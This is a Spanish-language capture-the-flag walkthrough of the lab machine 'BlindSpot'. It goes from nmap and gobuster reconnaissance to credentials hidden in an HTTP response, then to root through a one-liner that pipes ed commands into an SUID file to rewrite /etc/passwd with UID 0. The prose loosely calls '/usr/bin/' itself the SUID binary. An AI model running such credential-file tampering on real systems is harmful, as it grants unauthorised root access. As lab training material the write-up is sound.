# BlindSpot — Resolución

Documentación paso a paso del compromiso de la máquina **BlindSpot**, desde el reconocimiento inicial hasta la obtención de acceso root completo.

---

## 1. Reconocimiento

### Escaneo de puertos

Se realizó un escaneo completo de puertos TCP sobre el objetivo para identificar los servicios expuestos:

```bash
nmap -p- -Pn --min-rate 5000 192.168.1.61
```

Solo se encontraron dos puertos abiertos: **22/tcp (SSH)** y **80/tcp (HTTP)**.

![Resultado del escaneo con Nmap](Images/01-nmap-scan.png)

### Enumeración de directorios

Dado que había un servicio web expuesto en el puerto 80, se realizó fuerza bruta de directorios con Gobuster utilizando un diccionario de tamaño medio:

```bash
gobuster dir -u http://192.168.1.61/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

El escaneo finalizó sin revelar directorios ni archivos adicionales de interés.

![Escaneo de directorios con Gobuster](Images/02-gobuster-scan.png)

---

## 2. Acceso inicial

Al no obtener resultados en la enumeración de directorios, se inspeccionó directamente la página web. La página principal mostraba únicamente el mensaje **"Flag is not here"**, que resultó ser una pista y no un callejón sin salida.

![Mensaje en la página principal](Images/03-flag-not-here.png)

Siguiendo esa pista, se obtuvo la respuesta HTTP en bruto con `curl -s`, lo que reveló un bloque de caracteres invisibles/esteganográficos ocultos en el código fuente de la página:

```bash
curl -s http://192.168.1.61/
```

![Caracteres ocultos en la respuesta HTTP](Images/04-curl-steganography.png)

Al decodificar este contenido con un decodificador de esteganografía en línea se obtuvo un conjunto de credenciales:

```
flag{1nv151b13:invisible}
```

Esta flag funciona, en la práctica, como un par usuario/contraseña (`1nv151b13` / `invisible`), que se utilizó para autenticarse por SSH:

![Inicio de sesión SSH como 1nv151b13](Images/05-ssh-login.png)

---

## 3. Escalada de privilegios

### Obtención de la flag de usuario

Una vez dentro como el usuario `1nv151b13`, se recuperó la primera flag y se comprobaron los privilegios de `sudo`:

```bash
cat user.txt
sudo -l
```

El usuario no disponía de privilegios de `sudo` en la máquina, por lo que fue necesario buscar otra vía de escalada.

![Flag de usuario y comprobación fallida de sudo](Images/06-user-flag-sudo.png)

### Localización de un binario SUID

A continuación se realizó una búsqueda de binarios con el bit SUID activado en el sistema de archivos:

```bash
find / -perm -4000 2>/dev/null
```

Entre los resultados, destacó el propio `/usr/bin/` como ejecutable con permisos SUID: una configuración incorrecta e inusual, y por tanto explotable.

![Resultado de la búsqueda de binarios SUID, con /usr/bin/ señalado](Images/07-suid-find.png)

### Explotación de la configuración incorrecta del SUID

En esta distribución en particular (basada en Alpine), el bit SUID activado en `/usr/bin/` permite invocar el editor de texto `ed` con privilegios elevados. Esto puede aprovecharse para editar directamente `/etc/passwd` y cambiar el UID del usuario actual a `0`, promocionándolo efectivamente a `root`:

```bash
printf 'e /etc/passwd\ns,1nv151b13:x:1000:1000,1nv151b13:x:0:0,\nw\nq\n' | '/usr/bin/ '
```

Tras modificar `/etc/passwd`, al volver a autenticarse por SSH se obtiene una shell con UID `0`, lo que otorga acceso completo a `/root` y a la flag final:

![Shell de root y flag de root](Images/08-root-privesc.png)

```
flag{root-8083a5afb210d1ec3384979780320c1b}
```

---

## Resumen

| Etapa | Técnica |
|---|---|
| Reconocimiento | Escaneo completo de puertos con `nmap` |
| Enumeración | Fuerza bruta de directorios con `gobuster` (sin resultados) |
| Acceso inicial | Texto oculto/esteganográfico en la respuesta HTTP, decodificado en credenciales SSH |
| Escalada de privilegios | Configuración incorrecta de SUID en `/usr/bin/`, explotada mediante `ed` para reescribir `/etc/passwd` y elevar el UID a `0` |

**Flags obtenidas:**
- Usuario: `flag{user-1f1ae47bd96611161d31fc093e6100ac}`
- Root: `flag{root-8083a5afb210d1ec3384979780320c1b}`
